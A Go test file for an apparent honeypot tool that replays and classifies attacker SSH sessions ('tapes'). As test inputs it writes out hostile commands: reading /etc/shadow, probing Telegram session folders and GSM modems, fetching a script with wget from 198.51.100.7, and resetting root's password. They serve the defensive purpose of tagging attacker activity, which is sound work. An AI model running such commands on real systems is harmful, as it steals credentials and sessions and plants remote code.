package main

import (
	"encoding/json"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func tapeCmds(at time.Time, pairs ...string) []Cmd {
	out := []Cmd{}
	for i := 0; i+1 < len(pairs); i += 2 {
		out = append(out, Cmd{Cmd: cut(pairs[i], 200), Out: pairs[i+1], full: pairs[i], at: at.Add(time.Duration(i/2) * 1500 * time.Millisecond)})
	}
	return out
}

func TestTapeSpots(t *testing.T) {
	long := "ls -la ~/.local/share/TelegramDesktop/tdata /home/*/.local/share/TelegramDesktop/tdata " + strings.Repeat("/x ", 60) + "/dev/ttyGSM* /var/log/smsd.log"
	for _, c := range []struct{ cmd, out, want string }{
		{"/ip cloud print", "bash: /ip: No such file or directory", "router"},
		{"ifconfig", "eno1: flags", "net"},
		{"uname -a", "Linux", "rack"},
		{"ps -ef | grep '[Mm]iner'", "", "proc"},
		{long, "ls: cannot access '/root/.local/share/TelegramDesktop/tdata': No such file or directory\ncrw-rw---- 1 root dialout 188, 0 /dev/ttyGSM0\n/home/accounting/.local/share/TelegramDesktop/tdata:", "tele! modem!"},
		{"ls /dev/ttyGSM*", "ls: cannot access '/dev/ttyGSM*': No such file or directory", "modem"},
		{"cat /etc/shadow", "root:$6$x", "keys!+"},
		{"cat /etc/shadow | head -2", "root:$6$x", "keys!+"},
		{"id; cat /etc/shadow", "uid=0(root)", "rack keys"},
		{"cat /etc/shadow", "cat: /etc/shadow: Permission denied", "keys"},
		{"ls /srv/invoices", "vip_clients.xlsx", "files!"},
		{"cd /tmp; wget http://198.51.100.7/a.sh", "", "drop!"},
		{"crontab -l", "", "boot"},
		{"echo Hi | cat -n", "1 Hi", "desk"},
		{"", "", "desk"},
	} {
		got := []string{}
		for _, s := range tapeSpots(c.cmd, c.out) {
			x := s.Place
			if s.Found != "" {
				x += "!"
			}
			if s.Open {
				x += "+"
			}
			got = append(got, x)
		}
		if g := strings.Join(got, " "); g != c.want {
			t.Errorf("%.40q: %q, want %q", c.cmd, g, c.want)
		}
	}
}

func TestTapeTimesAndLimits(t *testing.T) {
	now := time.Now()
	c := tapeCmds(now, "uname -a", "Linux", "cat /proc/cpuinfo", strings.Repeat("model name\n", 1792), "nope", "bash: nope: command not found", "echo 'root:hunter2'|chpasswd", "")
	tp := newTape("198.51.100.7", "", now.Add(-time.Second), now.Add(6*time.Second), c)
	if tp.Est || tp.Steps[1].Ms != 1500 || tp.Secs != 6 {
		t.Errorf("times: %+v", tp)
	}
	if s := tp.Steps[1]; s.Lines != 1792 || !s.More || len(s.Out) > tapeOut {
		t.Errorf("answer: %d lines, more %v, %d bytes", s.Lines, s.More, len(s.Out))
	}
	if !tp.Steps[2].Miss || tp.Steps[0].Miss {
		t.Error("only the wrong command missed")
	}
	if strings.Contains(tp.Steps[3].Cmd, "hunter2") {
		t.Error("a planted password is in clear")
	}
	many := []string{}
	for i := 0; i < 200; i++ {
		many = append(many, "uname", "x")
	}
	if tp = newTape("198.51.100.7", "", now, now, tapeCmds(now, many...)); len(tp.Steps) != tapeSteps || tp.Total != 200 {
		t.Errorf("%d steps of %d", len(tp.Steps), tp.Total)
	}
	old := []Cmd{{Cmd: "id"}, {Cmd: "w"}}
	if tp = newTape("198.51.100.7", "", now, now.Add(10*time.Second), old); !tp.Est || tp.Steps[1].Ms != 5000 {
		t.Errorf("estimated: %+v", tp)
	}
}

func TestKeepTape(t *testing.T) {
	b := testBrain(t)
	now := time.Now()
	fin := func(ip string, pairs ...string) {
		b.finish(ip, "", now, now.Add(5*time.Second), tapeCmds(now, pairs...), false)
	}
	fin("198.51.100.1", "uname", "x") // one dull command is not worth a tape
	if len(b.S.Tapes) != 0 {
		t.Fatal("kept a single uname")
	}
	fin("198.51.100.2", "cat /etc/shadow", "root:x")
	fin("198.51.100.3", "id", "root", "w", "x")
	fin("198.51.100.4", "id", "root", "w", "x")
	if len(b.S.Tapes) != 2 || b.S.Tapes[0].Seen != 2 || b.S.Tapes[0].IP != "198.51.100.4" {
		t.Fatalf("same script: %+v", b.S.Tapes)
	}
	for i := 0; i < 60; i++ {
		fin("198.51.100.5", "id", "root", "echo "+strings.Repeat("a", i+1), "x")
	}
	bait := false
	for _, x := range b.S.Tapes {
		bait = bait || x.baited()
	}
	if len(b.S.Tapes) != tapeMax || !bait {
		t.Errorf("%d tapes, bait kept %v", len(b.S.Tapes), bait)
	}
}

// The full command reaches the tape from the shell log, and none of this the public side.
func TestBraindanceFromTheShell(t *testing.T) {
	b := testBrain(t)
	b.cfg.Public, b.cfg.DashPass = true, "p"
	cmd := "ls " + strings.Repeat("/nothing ", 40) + "/dev/ttyGSM0"
	line := func(status, c, out string) {
		j, _ := json.Marshal(map[string]any{"event": map[string]any{"Protocol": "SSH", "SourceIp": "198.51.100.9", "Status": status, "ID": "s1", "Command": c, "CommandOutput": out}})
		b.onShell(string(j))
	}
	line("Start", "", "")
	line("Interaction", "uname -a", "Linux")
	line("Interaction", cmd, "crw-rw---- 1 root dialout 188, 0 /dev/ttyGSM0")
	line("End", "", "")
	h := b.routes()
	get := func(path string, auth bool) *httptest.ResponseRecorder {
		r := httptest.NewRequest("GET", path, nil)
		if auth {
			r.SetBasicAuth("admin", "p")
		}
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		return w
	}
	var l struct {
		Tapes []struct {
			ID    string
			Steps int
			Bait  bool
		}
	}
	if json.Unmarshal(get("/api/braindance", true).Body.Bytes(), &l); len(l.Tapes) != 1 || l.Tapes[0].Steps != 2 || !l.Tapes[0].Bait {
		t.Fatalf("list: %+v", l)
	}
	var tp Tape
	json.Unmarshal(get("/api/braindance?id="+l.Tapes[0].ID, true).Body.Bytes(), &tp)
	if len(tp.Steps) != 2 || tp.Steps[1].Spots[0].Place != "modem" || tp.Est {
		t.Errorf("tape: %+v", tp)
	}
	if w := get("/api/braindance?id=nope", true); w.Code != 404 {
		t.Errorf("unknown tape: %d", w.Code)
	}
	for _, p := range []string{"/api/braindance", "/braindance"} {
		if w := get(p, false); w.Code != 401 {
			t.Errorf("%s without a password: %d", p, w.Code)
		}
		if w := get("/public"+p, false); w.Code != 404 {
			t.Errorf("/public%s: %d", p, w.Code)
		}
	}
	if s := get("/public/api/state", false).Body.String(); strings.Contains(s, "tapes") || strings.Contains(s, `"spots"`) {
		t.Error("tapes on the public side")
	}
}

func TestBraindancePageKnowsEveryPlace(t *testing.T) {
	for _, p := range append([]tapePlace{{ID: "desk"}}, tapePlaces...) {
		if !strings.Contains(string(braindanceHTML), "\n "+p.ID+":{") {
			t.Errorf("no place %q in the page", p.ID)
		}
	}
}
